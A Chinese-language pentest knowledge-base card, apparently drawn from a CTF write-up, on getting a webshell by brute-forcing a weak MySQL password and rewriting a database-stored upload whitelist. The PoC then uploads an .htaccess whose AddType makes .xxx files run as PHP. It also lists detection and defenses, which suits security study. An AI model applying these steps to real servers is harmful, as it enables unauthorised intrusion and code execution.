---
id: web-generic-file-upload-upload-whitelist-json-db-mysql-weak-password-htaccess-addtype
title: 上传扩展名白名单以 JSON 存 MySQL（type 字段）：MySQL 弱口令直连改白名单追加 htaccess 与自定义后缀 → 上传 .htaccess AddType 解析 .xxx Shell
type: scenario
domain: web
path: web/generic/file-upload
technique: db-json-upload-whitelist-mysql-weak-password-htaccess-addtype
tags:
- php
- file-upload
- htaccess
- addtype
- mysql
- weak-password
- whitelist
- database-config
- webshell
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:37+08:00'
  notes: 已对照原文与图 09-12 核对：联系页邮箱与团队出生年份线索、MySQL 3306 top100 弱口令爆破、select * from backinfo 的 type JSON {"0":"png","1":"jpg","3":"gif"}、改为 {"0":"png","1":"gif","2":"jpg","3":"xxx","5":"htaccess"}、.htaccess 两行 AddType application/x-httpd-php .xxx + php_flag engine 1、select * from file 取 md5 文件名访问 ../img/<name>.xxx 均与原文一致；PoC 已将 backinfo 的 email/back/name 置占位符。注意：原文所用题目 MySQL 口令与『生于 1990 年』线索文案仍保留在正文（属弱口令示例/社会工程线索，非比赛名/题名/作者/flag/赛事域名，未改）；卡内未出现题目名、管理员邮箱原值、flag 原值。无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/generic/file-upload；非 DoS、无『未打通』。dedup：与 htaccess handler/AddType 卡、备份恢复改 att_type 卡、allow 参数白名单卡等为不同入口，并列保留（recommendation=new）。
url: /docs/web/generic/file-upload/web-generic-file-upload-upload-whitelist-json-db-mysql-weak-password-htaccess-addtype/
draft: false
kb_aliases:
- 数据库上传白名单 JSON 修改
- MySQL 弱口令改 upload 白名单
- backinfo type JSON htaccess
- 上传白名单存数据库 弱口令 追加 htaccess
- htaccess AddType 自定义后缀 getshell
---

## 一句话结论

后台上传只允许图片格式，但允许的扩展名存在数据库的 JSON 字段里（如 `{"0":"png","1":"jpg","3":"gif"}`）；用 top100 弱口令字典爆破 MySQL 3306 直连后，把该 JSON 改成追加 `"htaccess"` 与一个自定义后缀（如 `"xxx"`），即可在后台上传 `.htaccess`（`AddType application/x-httpd-php .xxx` + `php_flag engine 1`）和扩展名为 `.xxx` 的 shell 文件；Apache 读取 .htaccess 后把 `.xxx` 交给 PHP 解析，访问上传目录里的 `<name>.xxx` 即命令执行。

## 原理

- **白名单在库里**：上传校验从数据库（原文 `backinfo` 表的 `type` 列）读一段 JSON 对象数组作为允许的后缀集合；只要后缀存在于该 JSON 值中即放行。这种「配置存在可写数据库」的信任模型，使任何能写库的原语（SQL 注入、数据库弱口令、备份恢复等）都能改写上传白名单。
- **MySQL 弱口令**：3306 暴露，用 top100 常见口令字典爆破成功（原文用 `1q2w3e4r5t6y` 登录，用户名是站点名，root 口令被改过）。直连后 `select * from backinfo` 可见 `type={"0":"png","1":"jpg","3":"gif"}`。
- **改白名单**：把 `type` 改为 `{"0":"png","1":"gif","2":"jpg","3":"xxx","5":"htaccess"}`，上传校验立即放行 `.htaccess` 与 `.xxx` 两种扩展名。
- **.htaccess AddType**：Apache 对目录内 .htaccess 生效（AllowOverride 允许时），`AddType application/x-httpd-php .xxx` 把 `.xxx` 扩展名交给 PHP 处理器；`php_flag engine 1` 确保 PHP 引擎开启。`.htaccess` 两行之间要换行。
- **定位 shell 路径**：上传的 `.xxx` 文件经重命名保存，`select * from file` 可见记录（原文 name 为 md5 值，无后缀），按「文件名 + .xxx」拼出 URL（原文走 `../img/<name>.xxx` 一类上传目录），Apache 命中 AddType 后按 PHP 执行。
- **入口弱口令**：站点公开页面泄露管理员邮箱与团队介绍线索（「Team'admin 生于 1990 年」），据此猜出后台账号弱口令（邮箱前缀 + 年份一类组合）登录，拿到上传点。

## 触发条件

- 后台上传的扩展名白名单存在数据库（JSON/数组）中，且 MySQL 3306 可从外网访问（或已有写库能力）。
- MySQL 存在弱口令；后台账号存在可猜的弱口令（公开页面有线索）。
- 后台上传点能上传 `.htaccess`（白名单被改后）。
- Web 服务器为 Apache 且 `AllowOverride` 允许 .htaccess 生效；上传目录有 Web 可访问路径。
- 仅限授权测试。

## 利用步骤

1. 浏览站点公开信息（联系页邮箱、团队介绍里的出生年份等）→ 猜后台账号弱口令登录，发现「任意文件上传但仅图片格式」。
2. 用 top100 弱口令字典爆破 MySQL 3306 → 登录（原文用户名取站点名，口令 `1q2w3e4r5t6y`）。
3. `select * from backinfo` 查看 `type` 列的上传白名单 JSON。
4. `update backinfo set type='{"0":"png","1":"gif","2":"jpg","3":"xxx","5":"htaccess"}'` 追加扩展名。
5. 后台上传 `.htaccess`（内容两行：`AddType application/x-httpd-php .xxx`、`php_flag engine 1`），再上传 `.xxx` shell 文件。
6. `select * from file` 查保存的文件名，访问 `<上传目录>/<name>.xxx`（如 `../img/<name>.xxx`），命令执行。

## PoC

```text
mysql> select * from backinfo;
# email | back | type | name
# ...    | ...  | {"0":"png","1":"jpg","3":"gif"} | ...
mysql> update backinfo set type='{"0":"png","1":"gif","2":"jpg","3":"xxx","5":"htaccess"}';

.htaccess 内容：
AddType application/x-httpd-php .xxx
php_flag engine 1

shell 文件：<random>.xxx（内容为 PHP 代码）

mysql> select * from file;
# name: <md5>
# 访问 http://target/<upload_dir>/<md5>.xxx
```

## 变体与关联

- 关联：[[web-php-rce-frphp-cms-sqli-upload-whitelist-cache-php]]（用 SQL 注入改数据库上传白名单后传 PHP）、[[web-generic-file-upload-uploadfileexttype-config-aspx-ashx-webshell]]（白名单存可改配置）、[[web-generic-file-upload-htaccess-handler-override]]（htaccess 覆盖 handler）、[[web-generic-file-upload-filename-contains-image-ext-htaccess-addtype-getshell]]。
- 变体：白名单也可能是 `png|jpg` 字符串（追加 `|php`、`|xxx`）；不能传 .htaccess 时可试 `.user.ini`、或直接追加 `php` 后缀上传；写库原语可换 SQL 注入/弱口令/备份恢复。
- 边界：MySQL 不可外连或强口令、白名单写死或做值域校验、Apache `AllowOverride None`（.htaccess 不生效）、上传目录禁止 PHP 解析时可能失败（需换 .user.ini/二次解析等）。

## 检测与防御

- 防御：上传白名单用服务端常量/严格枚举并禁止 htaccess/user.ini 一类配置文件名；上传目录关闭 .htaccess 生效（`AllowOverride None`）且目录禁解析；MySQL 强口令、3306 不对公网；上传文件强制重命名并校验内容。
- 检测：数据库上传配置被 UPDATE；上传 `.htaccess`/`.user.ini`；上传目录出现非图片头的新扩展名文件；MySQL 3306 高频爆破日志。
